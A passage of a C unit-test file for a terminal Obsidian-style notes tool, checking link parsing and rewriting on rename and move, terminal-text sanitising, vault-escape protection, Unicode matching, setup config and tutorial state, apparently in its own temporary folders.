    char *argv[] = { "sh", "-c", "printf hi; exit 3", NULL };
    Buf o = {0};
    CHECK(hosts_run(argv, &o) == 3 && !strcmp(o.s, "hi"), "run a program, get its output");
    buf_free(&o);
}

static void test_audit_fixes(void)
{
    /* text printed on a terminal: no control characters get through */
    const char *raw = "a\033]0;x\a\tb\n\x7f\xC2\x9B" "c\xC2\xA0\xC2";
    char out[64];
    int pending = 0;
    size_t n = cn_safe_text(raw, strlen(raw), out, &pending);
    n += cn_safe_text("\x85" "d", 2, out + n, &pending);   /* a C1 split across pieces */
    out[n] = '\0';
    CHECK(!strcmp(out, "a?]0;x?\tb\n??c\xC2\xA0?d"), "safe text: [%s]", out);

    /* rename: not over edits made after the vault was read, not cut short */
    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    write_note(dir, "Target", "# Target\n");
    write_note(dir, "Linker", "see [[Target]]\n");
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "load");
    write_note(dir, "Linker", "see [[Target]]\nand a line added elsewhere\n");
    RenameReport rep;
    char err[400] = "";
    long t = vault_find_rel(&v, "Target");
    int rc = ops_rename(&v, (size_t)t, "Goal", 0, &rep, err, sizeof err);
    char path[1000];
    snprintf(path, sizeof path, "%s/Linker.md", dir);
    char *now = read_file(path);
    CHECK(rc == -1 && strstr(err, "changed on disk") && now && strstr(now, "a line added"),
          "rename keeps edits made since the vault was read: %d %s", rc, err);
    free(now);
    snprintf(path, sizeof path, "%s/Target.md", dir);
    CHECK(access(path, F_OK) == 0, "and renames nothing");
    vault_free(&v);

    char deep[700];                         /* a folder path near the limit */
    snprintf(deep, sizeof deep, "%s/%0400d", dir, 0);
    for (char *q = deep + strlen(dir) + 1; *q; q++)
        if ((q - deep) % 100 == 0)
            *q = '/';
    char mk[800];
    snprintf(mk, sizeof mk, "mkdir -p '%s'", deep);
    CHECK(system(mk) == 0, "mkdir deep");
    snprintf(path, sizeof path, "%s/A.md", deep);
    FILE *f = fopen(path, "w");
    fputs("# A\n", f);
    fclose(f);
    CHECK(vault_load(&v, dir) == 0, "load deep");
    long a = -1;
    for (size_t i = 0; i < v.count; i++)
        if (!strcmp(v.notes[i].title, "A"))
            a = (long)i;
    char name[160];
    memset(name, 'k', 150);
    name[150] = '\0';
    rc = ops_rename(&v, (size_t)a, name, 0, &rep, err, sizeof err);
    CHECK(rc == -1 && strstr(err, "too long"), "a rename that would cut the name short is refused: %s",
          err);
    vault_free(&v);
    Settings set;
    settings_defaults(&set);
    char rel[64];
    CHECK(ops_new_note_rel(&set, NULL, "a name far longer than the sixty-four bytes of room that this buffer has for it",
                           rel, sizeof rel) == -1, "a new note's name that does not fit is reported");
    snprintf(mk, sizeof mk, "rm -rf '%s'", dir);
    CHECK(system(mk) == 0, "cleanup");
}

/* The Markdown link a line holds, as links_scan_next sees it: target, anchor. */
static int md_link(const char *text, const char *want_t, const char *want_a)
{
    LinkScan sc;
    LinkSpan sp;
    links_scan_init(&sc, text);
    if (!links_scan_next(&sc, &sp))
        return want_t == NULL && want_a == NULL;
    char *t = links_span_target(&sp), *a = links_span_anchor(&sp);
    int ok = sp.md && ((!t && !want_t) || (t && want_t && !strcmp(t, want_t))) &&
             ((!a && !want_a) || (a && want_a && !strcmp(a, want_a)));
    if (!ok)
        printf("  [%s]: got %s # %s\n", text, t ? t : "(none)", a ? a : "(none)");
    free(t);
    free(a);
    return ok;
}

static void test_markdown_links(void)
{
    CHECK(md_link("see [Ann](people/Ann%20Lee.md) now", "people/Ann Lee", NULL), "encoded path");
    CHECK(md_link("[x](<people/Big Boss.md#Con tact>)", "people/Big Boss", "Con tact"), "<address>");
    CHECK(md_link("[x](../a/B.md#H%20two \"title\")", "../a/B", "H two"), "relative, anchor, title");
    CHECK(md_link("[x](/top/C.MD)", "top/C", NULL), "from the vault's top, .MD");
    CHECK(md_link("[here](#Plan)", NULL, "Plan"), "a heading in this note");
    CHECK(md_link("[a [b] c](D.md)", "D", NULL), "brackets in the text");
    CHECK(md_link("![](img/a%2Bb.png)", "img/a+b.png", NULL), "an attachment keeps its extension");
    CHECK(md_link("[w](https://x.org/a.md) [m](mailto:a@b) [o](obsidian://open)", NULL, NULL),
          "addresses with a scheme are not vault links");
    CHECK(md_link("- [x] (done) and - [ ] (todo)", NULL, NULL), "checkboxes are not links");
    CHECK(md_link("\\[x](D.md) `[y](D.md)` [z] (D.md) [v](D .md)", NULL, NULL),
          "escaped, code, a space before (, a space in the address");
    CHECK(md_link("[x](C:\\notes\\a.md)", "C:\\notes\\a", NULL), "a drive letter is not a scheme");
    char *d = links_url_decode("a%20b%zz%2", 10);
    CHECK(!strcmp(d, "a b%zz%2"), "bad escapes stay as written: [%s]", d);
    free(d);

    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char path[400];
    snprintf(path, sizeof path, "mkdir -p '%s/people' '%s/projects' '%s/img'", dir, dir, dir);
    CHECK(system(path) == 0, "mkdir");
    write_note(dir, "people/Ann Lee", "# Ann Lee\n## Contact\n");
    write_note(dir, "projects/Ann Lee", "# the other Ann Lee\n");
    write_note(dir, "projects/Plan",
               "[rel](../people/Ann%20Lee.md) [here](Ann%20Lee.md) [top](/people/Ann%20Lee.md)\n"
               "[strict](./Missing.md) [out](../../x.md) ![](../img/p.png) [[Ann Lee]]\n");
    snprintf(path, sizeof path, "%s/img/p.png", dir);
    FILE *f = fopen(path, "w");
    fclose(f);
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "load");
    long plan = vault_find_rel(&v, "projects/Plan"), ann = vault_find_rel(&v, "people/Ann Lee"),
         other = vault_find_rel(&v, "projects/Ann Lee");
    const char *from = v.notes[plan].rel;
    CHECK(vault_resolve_link(&v, from, "../people/Ann Lee", 1, NULL) == ann, "relative ../");
    CHECK(vault_resolve_link(&v, from, "Ann Lee", 1, NULL) == other,
          "the note's own folder first, as Obsidian does");
    CHECK(vault_resolve_link(&v, "Top", "Ann Lee", 1, NULL) == vault_resolve(&v, "Ann Lee"),
          "then by name");
    CHECK(vault_resolve_link(&v, from, "people/Ann Lee", 1, NULL) == ann, "from the top");
    CHECK(vault_resolve_link(&v, from, "./Missing", 1, NULL) == LINK_MISSING, "./ only relative");
    CHECK(vault_resolve_link(&v, from, "../../x", 1, NULL) == LINK_MISSING, "not out of the vault");
    CHECK(vault_resolve_link(&v, from, "../img/p.png", 1, NULL) == LINK_ATTACHMENT, "attachment");
    char *shown = NULL;
    CHECK(vault_resolve_link(&v, "projects/Plan", "./Ann Lee", 1, &shown) == other && shown &&
          !strcmp(shown, "projects/Ann Lee"), "./ finds the note beside it, by its path");
    free(shown);
    IdxVec back = {0};
    links_backlinks(&v, (size_t)ann, &back);
    CHECK(back.len == 1 && back.items[0] == (size_t)plan, "Markdown links count as backlinks");
    iv_free(&back);

    RenameReport rep;
    char err[400] = "";
    CHECK(ops_rename(&v, (size_t)ann, "Ann Smith (CEO)", 0, &rep, err, sizeof err) == 0, "rename: %s",
          err);
    snprintf(path, sizeof path, "%s/projects/Plan.md", dir);
    char *now = read_file(path);
    CHECK(now && strstr(now, "[rel](../people/Ann%20Smith%20%28CEO%29.md)") &&
          strstr(now, "[top](/people/Ann%20Smith%20%28CEO%29.md)") &&
          strstr(now, "[here](Ann%20Lee.md)"),
          "rename rewrites the Markdown links that led to it, encoded; not the others: %s",
          now ? now : "");
    free(now);
    vault_free(&v);

    write_note(dir, "M", "met Ann Smith (CEO) today\n");     /* L, in Markdown style */
    CHECK(vault_load(&v, dir) == 0, "reload");
    ann = vault_find_rel(&v, "people/Ann Smith (CEO)");
    MentionVec mv = {0};
    links_mentions(&v, (size_t)ann, &mv);
    CHECK(mv.len == 1 && ops_link_mention(&v, &mv.items[0], (size_t)ann, 1, err, sizeof err) == 0,
          "link a mention: %zu %s", mv.len, err);
    mentions_free(&mv);
    snprintf(path, sizeof path, "%s/M.md", dir);
    now = read_file(path);
    CHECK(now && !strcmp(now, "met [Ann Smith (CEO)](Ann%20Smith%20%28CEO%29.md) today\n"),
          "as a Markdown link: %s", now ? now : "");
    free(now);
    vault_free(&v);
    snprintf(path, sizeof path, "rm -rf '%s'", dir);
    CHECK(system(path) == 0, "cleanup");
}

/* Relative [[../wikilinks]], names in either Unicode form, links hidden in
 * comments or escaped, and the quick switcher ignoring accents. */
static void test_move(void)
{
    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char cmd[600], path[600];
    snprintf(cmd, sizeof cmd, "mkdir -p '%s/a' '%s/b' '%s/img' && echo x > '%s/img/p.png'",
             dir, dir, dir, dir);
    CHECK(system(cmd) == 0, "move: folders");
    write_note(dir, "a/Target", "[[./Sib]] [s](Sib.md) ![](../img/p.png) [[../b/Sib]]\n");
    write_note(dir, "a/Sib", "# Sib\n");
    write_note(dir, "b/Sib", "# Other Sib\n");
    write_note(dir, "Top", "[[Target]] [[a/Target|t]] [m](a/Target.md#H) [w](https://a/b)\n");
    write_note(dir, "b/Rel", "[[../a/Target]] [r](../a/Target.md)\n");

    Vault v;
    CHECK(vault_load_names(&v, dir) == 0 && v.count == 5, "names-only load finds every note");
    long t = vault_find_rel(&v, "a/Target");
    CHECK(t >= 0 && v.notes[t].text && !*v.notes[t].text, "names-only load reads no text");
    vault_free(&v);

    CHECK(vault_load(&v, dir) == 0, "move: load");
    CHECK(vault_resolve_link(&v, "b/Rel", "./Sib", 0, NULL) == vault_find_rel(&v, "b/Sib"),
          "[[./Sib]] is the Sib in the note's own folder");
    t = vault_find_rel(&v, "a/Target");
    RenameReport rep;
    char err[400] = "";
    CHECK(ops_move(&v, (size_t)t, ".git", 1, &rep, err, sizeof err) == -1, "move: no hidden folder");
    CHECK(ops_move(&v, (size_t)t, "a/", 1, &rep, err, sizeof err) == -1, "move: same folder");
    long s = vault_find_rel(&v, "a/Sib");
    CHECK(ops_move(&v, (size_t)s, "b", 1, &rep, err, sizeof err) == -1 && strstr(err, "exists"),
          "move: not over another note");
    CHECK(ops_move(&v, (size_t)t, "b", 1, &rep, err, sizeof err) == 0, "move: dry run");
    snprintf(path, sizeof path, "%s/a/Target.md", dir);
    CHECK(access(path, F_OK) == 0, "move: a dry run moves nothing");
    CHECK(ops_move(&v, (size_t)t, "/c/d/", 0, &rep, err, sizeof err) == 0 &&
          !strcmp(rep.new_rel, "c/d/Target"), "move: %s", err);
    vault_free(&v);

    struct { const char *note, *want; } want[] = {
        { "c/d/Target", "[[../../a/Sib]] [s](../../a/Sib.md) ![](../../img/p.png) [[../../b/Sib]]\n" },
        { "Top", "[[Target]] [[c/d/Target|t]] [m](c/d/Target.md#H) [w](https://a/b)\n" },
        { "b/Rel", "[[../c/d/Target]] [r](../c/d/Target.md)\n" },
    };
    for (size_t i = 0; i < sizeof want / sizeof *want; i++) {
        snprintf(path, sizeof path, "%s/%s.md", dir, want[i].note);
        char *got = read_file(path);
        CHECK(got && !strcmp(got, want[i].want), "move rewrites %s: %s", want[i].note,
              got ? got : "(none)");
        free(got);
    }
    CHECK(vault_load(&v, dir) == 0, "move: load again");
    size_t broken = 0;
    for (size_t i = 0; i < v.count; i++)
        for (size_t k = 0; k < v.notes[i].links.len; k++)
            broken += v.notes[i].link_idx[k] == LINK_MISSING;
    CHECK(broken == 0, "move: no link broken (%zu)", broken);
    vault_free(&v);
    snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
    CHECK(system(cmd) == 0, "cleanup");
}

static void test_review_fixes(void)
{
    links_are("%%[[hidden]]%% [[shown]]", "shown");
    links_are("%%\n[[hidden]]\n%% [[after]]", "after");
    links_are("<!-- [[hidden]]\n[[too]] --> [[after]]", "after");
    links_are("50% and 20% [[kept]]", "kept");
    links_are("\\[[escaped]] \\\\[[link]]", "link");
    links_are("`%%` [[after code]]", "after code");

    unsigned cp;
    CHECK(utf8_decode_nfc("e\xCC\x81x", &cp) == 3 && cp == 0xE9, "e + acute is \xC3\xA9");
    CHECK(utf8_decode_nfc("\xE1\x84\x80\xE1\x85\xA1", &cp) == 6 && cp == 0xAC00,
          "Hangul jamo compose");
    CHECK(str_ieq("Na\xC3\xAFve", "nai\xCC\x88ve"), "precomposed equals decomposed");
    CHECK(str_istr("a nai\xCC\x88ve note", "na\xC3\xAFve") != NULL, "found across forms");
    CHECK(fuzzy_score("Caf\xC3\xA9", "cafe") != FUZZY_NONE, "cafe finds Caf\xC3\xA9");
    CHECK(fuzzy_score("Cafe\xCC\x81", "caf\xC3\xA9") != FUZZY_NONE, "and the other forms");

    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char path[600];
    snprintf(path, sizeof path, "mkdir -p '%s/p/sub'", dir);
    CHECK(system(path) == 0, "mkdir");
    write_note(dir, "p/Alpha", "# Alpha\n");
    write_note(dir, "Alpha", "# another Alpha\n");
    write_note(dir, "p/sub/Beta", "up [[../Alpha]] and [[../../Alpha|root]] and [[../../../out]]\n");
    write_note(dir, "nai\xCC\x88ve", "decomposed name\n");
    write_note(dir, "Home", "[[na\xC3\xAFve]]\n");
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "load");
    long beta = vault_find_rel(&v, "p/sub/Beta");
    long pa = vault_find_rel(&v, "p/Alpha"), ra = vault_find_rel(&v, "Alpha");
    CHECK(vault_resolve_link(&v, "p/sub/Beta", "../Alpha", 0, NULL) == pa,
          "[[../Alpha]] is the one in the folder above");
    CHECK(vault_resolve_link(&v, "p/sub/Beta", "../../Alpha", 0, NULL) == ra,
          "[[../../Alpha]] the one at the top");
    CHECK(vault_resolve_link(&v, "p/sub/Beta", "../../../out", 0, NULL) == LINK_MISSING,
          "climbing out of the vault is missing");
    CHECK(vault_resolve_link(&v, "Home", "na\xC3\xAFve", 0, NULL) >= 0,
          "a precomposed link finds a decomposed name");
    RenameReport rep;
    char err[400] = "";
    int rc = ops_rename(&v, (size_t)pa, "Gamma", 0, &rep, err, sizeof err);
    snprintf(path, sizeof path, "%s/p/sub/Beta.md", dir);
    char *b = read_file(path);
    CHECK(rc == 0 && beta >= 0 && b &&
          !strcmp(b, "up [[../Gamma]] and [[../../Alpha|root]] and [[../../../out]]\n"),
          "rename rewrites the relative link to it alone: %s", b ? b : err);
    free(b);
    vault_free(&v);
    snprintf(path, sizeof path, "rm -rf '%s'", dir);
    CHECK(system(path) == 0, "cleanup");
}

static void test_rename_all_or_nothing(void)
{
    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char path[600];
    snprintf(path, sizeof path, "mkdir -p '%s/sub/B.md.cnotes-tmp'", dir);  /* B can't be */
    CHECK(system(path) == 0, "mkdir");                                       /* written */
    write_note(dir, "Target", "# Target\n");
    write_note(dir, "A", "see [[Target]]\n");
    write_note(dir, "sub/B", "and [[Target]]\n");
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "load");
    RenameReport rep;
    char err[400] = "";
    int rc = ops_rename(&v, (size_t)vault_find_rel(&v, "Target"), "Goal", 0, &rep, err, sizeof err);
    snprintf(path, sizeof path, "%s/A.md", dir);
    char *a = read_file(path);
    snprintf(path, sizeof path, "%s/Target.md", dir);
    CHECK(rc == -1 && strstr(err, "nothing was changed") && a && !strcmp(a, "see [[Target]]\n") &&
          access(path, F_OK) == 0, "a rename that can't write every note changes none: %s", err);
    free(a);
    snprintf(path, sizeof path, "%s/A.md.cnotes-tmp", dir);
    CHECK(access(path, F_OK) != 0, "and leaves no temporary files");
    vault_free(&v);
    snprintf(path, sizeof path, "rm -rf '%s'", dir);
    CHECK(system(path) == 0, "cleanup");
}

static void test_excluded(void)
{
    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char path[600];
    snprintf(path, sizeof path, "mkdir -p '%s/Archive'", dir);
    CHECK(system(path) == 0, "mkdir");
    write_note(dir, "Plan", "# Plan\nnginx config\n");
    write_note(dir, "Archive/Old", "nginx config, see Plan\n");
    write_note(dir, "Idea.draft", "nginx draft, Plan again\n");
    write_note(dir, "Planner", "plain\n");
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "load");
    CHECK(vault_exclude(&v, "/(a*)*\\1$/") == 1, "back-references are refused");
    CHECK(vault_exclude(&v, "Archive/\n/\\.draft\\.md$/\n/[unclosed/") == 1,
          "a bad regular expression is counted and skipped");
    CHECK(v.notes[vault_find_rel(&v, "Archive/Old")].excluded &&
          v.notes[vault_find_rel(&v, "Idea.draft")].excluded &&
          !v.notes[vault_find_rel(&v, "Plan")].excluded, "path starts and regexes match");
    IdxVec r = {0};
    search_notes(&v, "nginx", &r);
    CHECK(r.len == 1 && r.items[0] == (size_t)vault_find_rel(&v, "Plan"),
          "search leaves excluded notes out: %zu", r.len);
    iv_free(&r);
    search_notes(&v, "", &r);
    CHECK(r.len == v.count, "an empty search still lists them all");
    iv_free(&r);
    search_fuzzy(&v, "a", &r);
    CHECK(r.len >= 2 && !v.notes[r.items[0]].excluded && v.notes[r.items[r.len - 1]].excluded,
          "the switcher puts them last");
    iv_free(&r);
    MentionVec mv = {0};
    links_mentions(&v, (size_t)vault_find_rel(&v, "Plan"), &mv);
    CHECK(mv.len == 0, "their mentions are not unlinked mentions: %zu", mv.len);
    mentions_free(&mv);
    vault_exclude(&v, "");
    links_mentions(&v, (size_t)vault_find_rel(&v, "Plan"), &mv);
    CHECK(mv.len == 2, "without the patterns, they are: %zu", mv.len);
    mentions_free(&mv);
    unsigned long long before = vault_fingerprint(dir);
    CHECK(before == v.stamp, "the fingerprint matches the vault as loaded");
    write_note(dir, "Planner", "plain, edited\n");
    CHECK(vault_fingerprint(dir) != before, "an edit changes the fingerprint");
    vault_free(&v);
    snprintf(path, sizeof path, "rm -rf '%s'", dir);
    CHECK(system(path) == 0, "cleanup");
}

/* The Links pane's web links, Y's link text, and where cnotes remembers
 * your place. */
static void test_qol(void)
{
    StrVec u = {0};
    links_urls("See [docs](https://example.com/guide), <https://wiki.corp/x?a=1&b=2> and\n"
               "https://bare.example/y. Again https://example.com/guide! Not xhttps://no,\n"
               "nor http:// alone. (https://in.parens/z) and https://wiki/Page_(name) and\n"
               "\"https://quoted.example/q\" `https://code.example/c`", &u);
    const char *want[] = { "https://example.com/guide", "https://wiki.corp/x?a=1&b=2",
                           "https://bare.example/y", "https://in.parens/z",
                           "https://wiki/Page_(name)", "https://quoted.example/q",
                           "https://code.example/c" };
    int same = u.len == sizeof want / sizeof *want;
    for (size_t i = 0; same && i < u.len; i++)
        same = !strcmp(u.items[i], want[i]);
    CHECK(same, "links_urls: each URL once, in order, without the text around it (%zu found%s%s)",
          u.len, u.len ? ", first: " : "", u.len ? u.items[0] : "");
    sv_free(&u);
    links_urls("", &u);
    links_urls("no links here: http:, https:/x", &u);
    CHECK(u.len == 0, "links_urls: nothing that is not a URL");
    sv_free(&u);

    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    write_note(dir, "Home", "# Home\n");
    write_note(dir, "My Note", "# My Note\n");
    char sub[600];
    snprintf(sub, sizeof sub, "%s/Archive", dir);
    mkdir(sub, 0700);
    write_note(sub, "Home", "# old Home\n");
    Vault v;
    CHECK(vault_load(&v, dir) == 0, "load the vault");
    Buf b = {0};
    long home = vault_find_rel(&v, "Home"), mine = vault_find_rel(&v, "My Note"),
         old = vault_find_rel(&v, "Archive/Home");
    ops_link_text(&v, (size_t)mine, 0, &b);
    CHECK(b.s && !strcmp(b.s, "[[My Note]]"), "Y: [[Title]] (%s)", b.s ? b.s : "");
    buf_free(&b);
    ops_link_text(&v, (size_t)mine, 1, &b);
    CHECK(b.s && !strcmp(b.s, "[My Note](My%20Note.md)"), "Y, markdown: [Title](Title.md) (%s)",
          b.s ? b.s : "");
    buf_free(&b);
    ops_link_text(&v, (size_t)(vault_resolve(&v, "Home") == home ? old : home), 0, &b);
    CHECK(b.s && strchr(b.s, '/'), "Y: a title another note answers to gets its path (%s)",
          b.s ? b.s : "");
    buf_free(&b);
    vault_free(&v);

    const char *was = getenv("XDG_STATE_HOME");
    char *keep = was ? xstrdup(was) : NULL;
    setenv("XDG_STATE_HOME", "/st", 1);
    char *p1 = cn_state_path(dir, "place"), *p2 = cn_state_path(dir, "remind");
    char *p3 = cn_state_path("/elsewhere", "place");
    CHECK(p1 && !strncmp(p1, "/st/cnotes/place-", 17) && p2 && !strncmp(p2, "/st/cnotes/remind-", 18) &&
          strcmp(p1 + 17, p2 + 18) == 0 && p3 && strcmp(p1, p3) != 0,
          "cn_state_path: one name per vault, per kind (%s)", p1 ? p1 : "");
    free(p1);
    free(p2);
    free(p3);
    if (keep)
        setenv("XDG_STATE_HOME", keep, 1);
    else
        unsetenv("XDG_STATE_HOME");
    free(keep);
    char cmd[700];
    snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
    CHECK(system(cmd) == 0, "clean up");
}

/* First-time setup's core: the config file's lines, install commands,
 * Obsidian's vault list, saving. */
static void test_setup(void)
{
    Buf t = {0};
    buf_adds(&t, "# editor = emacs (a comment)\n  editor   = vim\neditor_x = 1\nclipboard = xsel\n");
    CHECK(setup_config_set(&t, "editor", "nano") == 0 &&
          !strcmp(t.s, "# editor = emacs (a comment)\neditor = nano\neditor_x = 1\nclipboard = xsel\n"),
          "setup_config_set: the line that sets it, not the comment or a longer key (%s)", t.s);
    CHECK(setup_config_set(&t, "mouse", "off") == 0 && strstr(t.s, "xsel\nmouse = off\n"),
          "setup_config_set: a new setting goes at the end");
    buf_free(&t);
    buf_adds(&t, "theme = mono");           /* (no line break at the end) */
    CHECK(setup_config_set(&t, "vault", "/v") == 0 && !strcmp(t.s, "theme = mono\nvault = /v\n"),
          "setup_config_set: after a last line with no line break (%s)", t.s);
    CHECK(setup_config_set(&t, "vault", "a\nb") == -1 && setup_config_set(&t, "a b", "x") == -1 &&
          setup_config_set(&t, "", "x") == -1, "setup_config_set: one line, one word");
    buf_free(&t);

    StrVec a = {0};
    CHECK(setup_install_argv(PM_DNF, "tmux picocom", 0, &a) == 0 && a.len == 6 &&
          !strcmp(a.items[0], "sudo") && !strcmp(a.items[1], "dnf") && !strcmp(a.items[3], "-y") &&
          !strcmp(a.items[5], "picocom"), "install: sudo dnf install -y ...");
    sv_free(&a);
    CHECK(setup_install_argv(PM_APT, "telnet", 1, &a) == 0 && !strcmp(a.items[0], "apt-get"),
          "install: as root, no sudo");
    sv_free(&a);
    CHECK(setup_install_argv(PM_BREW, "--cask tigervnc-viewer", 0, &a) == 0 && a.len == 4 &&
          !strcmp(a.items[0], "brew") && !strcmp(a.items[2], "--cask"),
          "install: Homebrew never with sudo, casks too");
    sv_free(&a);
    CHECK(setup_install_argv(PM_PACMAN, "tmux", 1, &a) == 0 && !strcmp(a.items[2], "--needed"),
          "install: pacman -S --needed --noconfirm");
    sv_free(&a);
    CHECK(setup_install_argv(PM_NONE, "tmux", 0, &a) == -1 && a.len == 0,
          "install: nothing without a package manager");

    const SetupNeed *nd[4];
    size_t n = setup_needs(FEAT_SESSIONS, nd, 4);
    CHECK(n == 2 && !strcmp(nd[0]->progs, "tmux") && nd[1]->pkg[PM_APT] &&
          !strcmp(nd[1]->pkg[PM_APT], "openssh-client") && !strcmp(nd[1]->pkg[PM_DNF], "openssh-clients"),
          "sessions need tmux and ssh, as each system names them");
    n = setup_needs(FEAT_TELNET, nd, 4);
    CHECK(n == 1 && !strcmp(nd[0]->pkg[PM_PACMAN], "inetutils") &&
          !strcmp(nd[0]->pkg[PM_APK], "busybox-extras"), "telnet's packages differ by system");
    CHECK(setup_have_any("sh no-such-program-here") && !setup_have_any("no-such-program-here"),
          "setup_have_any: any one of them");
    for (int f = 0; f < FEAT_COUNT; f++)
        CHECK(setup_feature_name(f)[0] && setup_feature_why(f)[0], "feature %d has a name", f);

    char dir[] = "/tmp/cnotes-unit-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    char path[700], v1[700], body[2000];
    const char *was_home = getenv("HOME"), *was_x = getenv("XDG_CONFIG_HOME");
    char *keep_home = was_home ? xstrdup(was_home) : NULL, *keep_x = was_x ? xstrdup(was_x) : NULL;
    setenv("HOME", dir, 1);
    unsetenv("XDG_CONFIG_HOME");
    unsetenv("CNOTES_CONFIG");
    snprintf(v1, sizeof v1, "%s/Vault One", dir);
    mkdir(v1, 0700);
#ifdef __APPLE__
    snprintf(path, sizeof path, "%s/Library/Application Support/obsidian/obsidian.json", dir);
#else
    snprintf(path, sizeof path, "%s/.config/obsidian/obsidian.json", dir);
#endif
    cn_mkdir_parents(path);
    snprintf(body, sizeof body, "{\"vaults\":{\"a1\":{\"path\":\"%s\",\"ts\":1,\"open\":true},"
             "\"b2\":{\"path\":\"%s/gone\",\"ts\":2}}}", v1, dir);
    write_file_atomic(path, body, strlen(body));
    StrVec vs = {0};
    setup_obsidian_vaults(&vs);
    CHECK(vs.len == 1 && !strcmp(vs.items[0], v1), "Obsidian's vaults: those that are there (%zu)",
          vs.len);
    sv_free(&vs);

    char err[300] = "", nv[800];
    snprintf(nv, sizeof nv, "%s/new/Notes", dir);
    CHECK(setup_save(nv, "nano", 0, 1, 1, "journal", "07:30", err, sizeof err) == 0,
          "setup_save (%s)", err);
    snprintf(path, sizeof path, "%s/.config/cnotes/config", dir);
    char *cfg = read_file(path);
    struct stat st;
    CHECK(cfg && strstr(cfg, "\nvault = ") && strstr(cfg, "\neditor = nano\n") &&
          strstr(cfg, "\nmouse = off\n") && strstr(cfg, "\ntheme = colorblind\n") &&
          strstr(cfg, "\nlink_style = markdown\n") && strstr(cfg, "\ndaily_folder = journal\n") &&
          strstr(cfg, "\nremind_at = 07:30\n") && cfg[0] == '#',
          "setup_save: the settings, under a word on what the file is");
    CHECK(stat(nv, &st) == 0 && S_ISDIR(st.st_mode), "setup_save: a new vault's folder is made");
    free(cfg);
    Settings sset;
    char serr[300] = "";
    CHECK(settings_load(&sset, serr, sizeof serr) == 0 && !strcmp(sset.editor, "nano") &&
          sset.theme == THEME_COLORBLIND && sset.markdown_links && sset.remind_at == 7 * 60 + 30,
          "what setup writes, cnotes reads back (%s)", serr);
    snprintf(nv, sizeof nv, "%s/new/Notes/afile", dir);
    write_file_atomic(nv, "x", 1);
    CHECK(setup_save(nv, "", 1, 0, 0, "", "", err, sizeof err) == -1 && strstr(err, "not a folder"),
          "setup_save: a file is not a vault");

    if (keep_home)
        setenv("HOME", keep_home, 1);
    if (keep_x)
        setenv("XDG_CONFIG_HOME", keep_x, 1);
    free(keep_home);
    free(keep_x);
    char cmd[800];
    snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
    CHECK(system(cmd) == 0, "clean up");
}

/* The tutorial's practice vault and where you are in it (tutorial.c). */
static void test_tutorial(void)
{
    char dir[] = "/tmp/cnotes-tut-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    const char *was = getenv("XDG_STATE_HOME");
    char *keep = was ? xstrdup(was) : NULL;
    setenv("XDG_STATE_HOME", dir, 1);
    char *vp = tutorial_vault_path();
    CHECK(vp && strstr(vp, "/cnotes/tutorial-vault"), "the practice vault: in the state folder");
    char vault[600], path[700];
    snprintf(vault, sizeof vault, "%s/v", dir);
    CHECK(tutorial_write_vault(vault, 0) == 0, "tutorial_write_vault");
    size_t nfiles = 0;
    int all = 1;
    for (const TutorialFile *f = TUTORIAL_FILES; f->path; f++, nfiles++) {
        snprintf(path, sizeof path, "%s/%s", vault, f->path);
        struct stat st;
        all &= stat(path, &st) == 0 && st.st_size > 0;
    }
    CHECK(all && nfiles > 20, "every practice note written (%zu)", nfiles);
    snprintf(path, sizeof path, "%s/Groceries.md", vault);
    FILE *f = fopen(path, "w");
    if (f) {
        fputs("changed\n", f);
        fclose(f);
    }
    snprintf(path, sizeof path, "%s/My notes.md", vault);
    f = fopen(path, "w");
    if (f) {
        fputs("made in a lesson\n", f);
        fclose(f);
    }
    snprintf(path, sizeof path, "%s/Mine.md", vault);
    f = fopen(path, "w");
    if (f) {
        fputs("mine\n", f);
        fclose(f);
    }
    tutorial_write_vault(vault, 0);
    snprintf(path, sizeof path, "%s/Groceries.md", vault);
    char *t = read_file(path);
    CHECK(t && !strcmp(t, "changed\n"), "again: notes that are there are left alone");
    free(t);
    tutorial_reset(vault, "Groceries.md");
    t = read_file(path);
    CHECK(t && strstr(t, "- [ ] garlic"), "tutorial_reset: a practice note as it was");
    free(t);
    tutorial_reset(vault, "My notes.md");
    snprintf(path, sizeof path, "%s/My notes.md", vault);
    struct stat st;
    CHECK(stat(path, &st) != 0, "tutorial_reset: a note a lesson made is removed");
    snprintf(path, sizeof path, "%s/My first note.md", vault);
    f = fopen(path, "w");
    if (f)
        fclose(f);
    tutorial_write_vault(vault, 1);
    CHECK(stat(path, &st) != 0, "fresh: the lessons' notes are removed");
    snprintf(path, sizeof path, "%s/Mine.md", vault);
    t = read_file(path);
    CHECK(t && !strcmp(t, "mine\n"), "fresh: your own notes are kept");
    free(t);

    TutorialProgress p;
    tutorial_load(&p);
    CHECK(p.lesson == 0 && p.step == 0 && p.done == 0, "no progress yet: the start");
    p.lesson = 4;
    p.step = 2;
    p.done = 0x1f;
    tutorial_save(&p);
    TutorialProgress q;
    tutorial_load(&q);
    CHECK(q.lesson == 4 && q.step == 2 && q.done == 0x1f, "progress: saved and read back");
    snprintf(path, sizeof path, "%s/cnotes/tutorial", dir);
